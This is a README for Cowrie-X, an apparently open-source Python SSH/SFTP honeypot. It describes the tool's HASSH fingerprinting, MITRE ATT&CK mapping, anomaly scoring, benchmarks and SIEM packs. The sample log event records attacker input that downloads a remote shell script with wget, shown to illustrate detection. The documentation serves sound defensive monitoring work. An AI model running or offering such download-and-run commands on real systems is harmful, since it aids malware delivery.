<p align="center">
  <img src="assets/cowrie-x-banner.png" alt="Cowrie-X Banner" width="100%" />
</p>

<p align="center">
  <img src="https://img.shields.io/badge/python-3.11%2B-3776AB?style=for-the-badge&logo=python&logoColor=white" alt="Python 3.11+" />
  <img src="https://img.shields.io/badge/license-MIT-10B981?style=for-the-badge" alt="MIT License" />
  <img src="https://img.shields.io/badge/protocol-AsyncSSH%20%2B%20SFTP%20%2B%20Telnet-0EA5E9?style=for-the-badge" alt="AsyncSSH + SFTP + Telnet" />
  <img src="https://img.shields.io/badge/SIEM-Wazuh%20%7C%20ELK%20%7C%20Splunk-6366F1?style=for-the-badge" alt="SIEM Ready" />
  <a href="https://github.com/kontoldemon/meowowm/actions/workflows/ci.yml"><img src="https://github.com/kontoldemon/meowowm/actions/workflows/ci.yml/badge.svg?branch=main" alt="Cowrie-X CI" /></a>
  <a href="https://github.com/kontoldemon/meowowm/actions/workflows/benchmark.yml"><img src="https://github.com/kontoldemon/meowowm/actions/workflows/benchmark.yml/badge.svg?branch=main" alt="Head-to-Head Benchmark vs Cowrie" /></a>
  <a href="https://kontoldemon.github.io/meowowm/"><img src="https://img.shields.io/badge/website-live-B31E24?style=for-the-badge" alt="Website" /></a>
</p>

<p align="center">
  <a href="https://kontoldemon.github.io/meowowm/">Website</a> &bull;
  <a href="#live-demo">Live Demo</a> &bull;
  <a href="#cowrie-x-vs-classic-cowrie">Cowrie-X vs. Cowrie</a> &bull;
  <a href="#measured-performance">Benchmarks</a> &bull;
  <a href="docs/INSTALLATION.md">Installation</a> &bull;
  <a href="docs/CONFIGURATION.md">Configuration</a> &bull;
  <a href="#siem-integrations">SIEM Packs</a>
</p>

---

**Cowrie-X** is a lightweight, standalone, next-generation **AsyncSSH honeypot** inspired by Cowrie's interaction model, built from the ground up with native **HASSH client fingerprinting**, **homoglyph-normalized MITRE ATT&CK mapping**, **IsolationForest anomaly detection**, **evidence-based session risk scoring (0-100)**, **SFTP payload quarantine**, opt-in **Telnet/HTTP/DNS deception traps**, and an optional **API-key hybrid LLM Virtual File System (VFS)**.

> **Note:** Cowrie-X is an independent open-source clean-room Python honeypot and is not affiliated with the upstream Cowrie project.

## Live Demo

<p align="center">
  <img src="assets/cowrie-x-demo.gif" alt="Cowrie-X Live Terminal Demo" width="96%" />
</p>

## Architecture

```mermaid
flowchart LR
    A["Internet Attacker (SSH / SFTP / Telnet / HTTP / DNS)"] --> B["AsyncSSH & SFTP Sensor + Optional Traps"]
    B --> C["HASSH Fingerprint + Rate Limiter"]
    B --> D["Hybrid VFS + Optional API-Key LLM"]
    B --> E["SHA256 Payload Quarantine"]
    C --> F["MITRE ATT&CK (61 Homoglyphs) + IsolationForest"]
    D --> F
    F --> G["Evidence-Based Risk Scorer (0-100)"]
    G --> H["EventBus: JSONL / Cowrie-Compat / Webhook / Syslog"]
    H --> I["CLI stats & asciinema replay / Wazuh / ELK / Splunk"]
```

## Cowrie-X vs. Classic Cowrie

Cowrie is the gold-standard SSH/Telnet honeypot for logging, proxy mode, and session replay. **Cowrie-X** builds on that interaction model for modern Python 3.11+ deployments that want built-in threat classification, ML scoring, and zero-database triage out of the box:

| Feature | Classic Cowrie | Cowrie-X |
| --- | --- | --- |
| **Async Runtime** | Twisted (`twisted.conch`) | Modern `asyncio` + `asyncssh` (Python 3.11+) |
| **SSH / SFTP Interaction** | Medium-interaction shell, SFTP, SSH proxy mode | AsyncSSH shell, exec, **SFTP & SCP** upload quarantine; password, keyboard-interactive & public-key SHA256 capture |
| **HASSH Fingerprinting** | Logs raw HASSH hash | Built-in **33-signature HASSH DNA** classifier + optional **auto-drop** mode |
| **MITRE ATT&CK Mapping** | External SIEM / post-processing | Built-in **22 TTPs** + **61-entry Unicode homoglyph normalization** |
| **ML Anomaly Detection** | Not built-in | Built-in persistent **16-feature IsolationForest** detector |
| **Session Risk Scoring** | Not built-in | Built-in **evidence-based 0-100 scorer** (deduplicated per TTP, critical TTP alerts) |
| **Canary Honey-Tokens** | Custom honeyfs files | Built-in canary credential files + dedicated `honeytoken.access` alert event |
| **Anti-Fingerprinting** | Configurable banners / honeyfs | 2nd-attempt realistic auth pacing, `80 ms` banner delay, per-IP rate limiting (`30/IP/min`) |
| **LLM Shell Emulation** | Experimental LLM backend | Optional API-key LLM fallback (OpenAI/DeepSeek/Gemini/Groq/Anthropic) with 8s timeout & hourly budget |
| **Multi-Protocol Traps** | SSH + Telnet | SSH + SFTP + opt-in zero-dependency **Telnet**, **HTTP** (`/.env`, `/wp-login.php`) & **UDP DNS** traps |
| **Simulated Shell Commands** | Python command modules + custom commands | 94 Linux utilities (189 aliases), VFS-backed file flags (`head`/`tail`/`wc`/`cat`), deterministic mock + optional LLM fallback |
| **CLI Triage & Replay** | Separate `playlog` utility | Built-in `cowrie-x watch` live tail, `stats` analytics, `replay --timed` & **`--asciinema`** `.cast` export |
| **SIEM Compatibility** | Native Cowrie JSONL | Native `cowriex` JSONL **or** drop-in `output.format: cowrie` + Wazuh, ELK & Splunk packs |

## Measured Performance

<p align="center">
  <img src="assets/cowrie-x-benchmark.png" alt="Cowrie-X vs Classic Cowrie Verified Linux Docker Benchmark" width="100%" />
</p>

All head-to-head numbers below were directly measured on **Ubuntu 24.04 LTS (Docker, Python 3.12)** against `cowrie/cowrie:latest` via [`scripts/benchmark_vs_cowrie.sh`](scripts/benchmark_vs_cowrie.sh) ([verified CI run `#50748999379`](https://github.com/kontoldemon/meowowm/actions/runs/50748999379)):

| Metric | Cowrie-X | Classic Cowrie | Verified Result |
| --- | :---: | :---: | :---: |
| **p95 SSH Session + `id` Exec Latency** (40 sessions) | **12.79 ms** | 48.17 ms | **3.77x faster p95** |
| **Cold Container Startup → Live `SSH-2.0` Banner** | **497.2 ms** | 625.5 ms | **1.26x faster boot** |
| **Idle Container RAM (`docker stats`)** | **36.58 MiB** | 46.38 MiB | **1.27x lighter (21% less RAM)** |
| **In-Sensor MITRE ATT&CK + Risk Scorer** (61 homoglyphs + 22 TTPs) | **36,422 events/sec** (`27.5 µs`/cmd) | External SIEM | **Built-in sub-ms** |
| **In-Sensor IsolationForest ML** (16 features) | **151.9 events/sec** (`4.71 ms` p50) | Not built-in | **Built-in ML** |

> **Transparent ML trade-off:** Once `IsolationForest` lazy-loads at command #10, container RSS rises to `105.3 MiB` (vs `59.8 MiB` for Classic Cowrie) and 12-way concurrent bursts run at `54.8 sessions/sec` with full ML + MITRE active (vs `166.7 sessions/sec` raw un-scored Twisted logging). Reproduce anytime with `bash scripts/benchmark_vs_cowrie.sh` (full details in [`docs/BENCHMARKS.md`](docs/BENCHMARKS.md)).

## Documentation

- **[Installation Guide](docs/INSTALLATION.md):** Docker Compose, Linux `systemd` service, `iptables` port `22 → 2222` redirect, GeoIP2 setup
- **[Configuration Reference](docs/CONFIGURATION.md):** Full YAML schema, persona profiles, API-key LLM, and `COWRIEX_*` environment overrides
- **[Benchmarks & Reproducibility](docs/BENCHMARKS.md):** Measured throughput/latency and side-by-side Docker benchmark harness

## Quick Start

### 1. Local Python (3.11+)

```bash
git clone https://github.com/kontoldemon/meowowm.git
cd meowowm
pip install -e .
cowrie-x run
```

Out of the box, Cowrie-X:
1. Auto-generates an Ed25519 SSH host key at `var/lib/cowrie-x/ssh_host_ed25519_key`.
2. Listens on `0.0.0.0:2222` (SSH + SFTP) with zero external databases required.
3. Writes structured JSONL logs to `var/log/cowrie-x/events.jsonl` (rotating at 50 MB and keeping 3 backups by default), TTY recordings to `var/log/cowrie-x/tty/`, and quarantined SFTP uploads to `var/lib/cowrie-x/downloads/<sha256>`.

### Optional Protocol Traps

Disabled by default; enable any of them in `configs/cowrie-x.yaml`:

| Trap | Config | Default Port | Behaviour |
| --- | --- | --- | --- |
| Telnet | `protocols.telnet.enabled: true` | 2323/tcp | Login prompt → VFS/mock shell; reuses the same events and risk scorer |
| HTTP | `protocols.http.enabled: true` | 8081/tcp | Fake `/.env`, `/wp-login.php`, `/admin`; logs User-Agent + POST body (1 KB cap), 120 req/min per IP |
| DNS | `protocols.dns.enabled: true` | 5353/udp | Answers A queries with `protocols.dns.reply_ip` (`10.0.0.4`), logs `qtype`; 200 queries/min per IP |

### 2. Docker

```bash
docker compose up -d
```

### 3. CLI Commands

```bash
cowrie-x run -c configs/cowrie-x.yaml                      # Start SSH honeypot
cowrie-x run -c configs/profiles/iot-router.yaml           # Run with IoT router persona
cowrie-x init-config -o my-config.yaml                     # Generate default YAML config
cowrie-x stats var/log/cowrie-x/events.jsonl               # Summarize IPs, HASSH, MITRE, URLs
cowrie-x watch var/log/cowrie-x/events.jsonl --min-risk 30 # Live colored threat tail in terminal
cowrie-x seed-honeyfs -o honeyfs/ --profile alpine-3.18    # Export the generated deceptive VFS tree
cowrie-x replay var/log/cowrie-x/tty/<id>/tty.log --timed  # Timed terminal replay
cowrie-x replay var/log/cowrie-x/tty/<id>/tty.log --asciinema session.cast
cowrie-x version                                           # Show version
```

## Persona Profiles

| Profile | Path | Persona |
| --- | --- | --- |
| **Ubuntu Cloud** | `configs/profiles/ubuntu-cloud.yaml` | `OpenSSH_9.6p1` / `Ubuntu 24.04.1 LTS` (`prod-web-01`) |
| **Alpine Container** | `configs/profiles/alpine-container.yaml` | `OpenSSH_9.3` / `Alpine Linux v3.18` (`k8s-worker-04`) |
| **IoT Edge Router** | `configs/profiles/iot-router.yaml` | `dropbear_2022.83` / `OpenWrt 23.05.3` (`gw-edge-01`) |

## Optional API-Key LLM

Cowrie-X works with **zero API keys** using its fast local command registry and deterministic VFS. To enable dynamic AI shell responses for unfamiliar commands, install the `llm` extra and provide any API key (OpenAI, DeepSeek, Gemini, Groq, Anthropic, or any OpenAI-compatible endpoint):

```bash
pip install -e ".[llm]"
export LLM_PROVIDER="openai"
export LLM_MODEL="openai/gpt-4o-mini"
export LLM_API_KEY="sk-..."
cowrie-x run
```

## Sample Enriched JSONL Event

<details>
<summary>Click to view a sample <code>cowriex.command.input</code> event</summary>

```json
{
  "timestamp": "2026-12-21T05:14:22.418201+00:00",
  "eventid": "cowriex.command.input",
  "session": "a7f3c912",
  "src_ip": "185.220.101.42",
  "src_port": 51904,
  "username": "root",
  "hassh": "0aa516aa4b28cae900741cb9578e527e",
  "client_version": "SSH-2.0-OpenSSH_8.9",
  "risk_score": 35,
  "mitre_techniques": ["T1021.004", "T1078", "T1105"],
  "new_techniques": ["T1105"],
  "high_risk": false,
  "input": "wget http://198.51.100.9/x86.sh",
  "anomaly": {
    "anomaly_score": 6.6,
    "heuristic_score": 6.6,
    "ml_score": 0.0,
    "ml_anomaly": false,
    "model_ready": false,
    "features": { "length": 0.06, "has_wget": 1.0 }
  }
}
```

</details>

## SIEM Integrations

Set `output.format: "cowrie"` in `configs/cowrie-x.yaml` for drop-in compatibility with existing Cowrie parsers, or use the included packs:

| Platform | Pack Location | Included |
| --- | --- | --- |
| **Wazuh** | `integrations/wazuh/` | `cowriex_rules.xml` (7 detection rules with MITRE IDs) + setup guide |
| **ELK / OpenSearch** | `integrations/elk/` | `cowriex-index-template.json` typed ECS-friendly mappings |
| **Splunk** | `integrations/splunk/` | `props.conf` JSON timestamping & field aliases |

## Development & Security

```bash
pip install -e ".[dev]"
pytest -v --cov=cowriex --cov-report=term-missing --cov-fail-under=90
ruff check src tests
bandit -q -r src/cowriex -lll
```

See [CONTRIBUTING.md](CONTRIBUTING.md) and [SECURITY.md](SECURITY.md) for guidelines and responsible disclosure.

## Disclaimer

- **Independent Project:** Cowrie-X is an independent, clean-room Python honeypot whose interaction model and documentation structure take inspiration from Cowrie. It is not affiliated with, endorsed by, or derived from the upstream Cowrie codebase; all trademarks belong to their respective owners.
- **Defensive Use Only:** Cowrie-X is built strictly for authorized defensive security monitoring, threat intelligence research, and isolated lab/DMZ deployments. Deploy only on infrastructure you own or have explicit permission to monitor.

## License

MIT License. See [LICENSE](LICENSE).
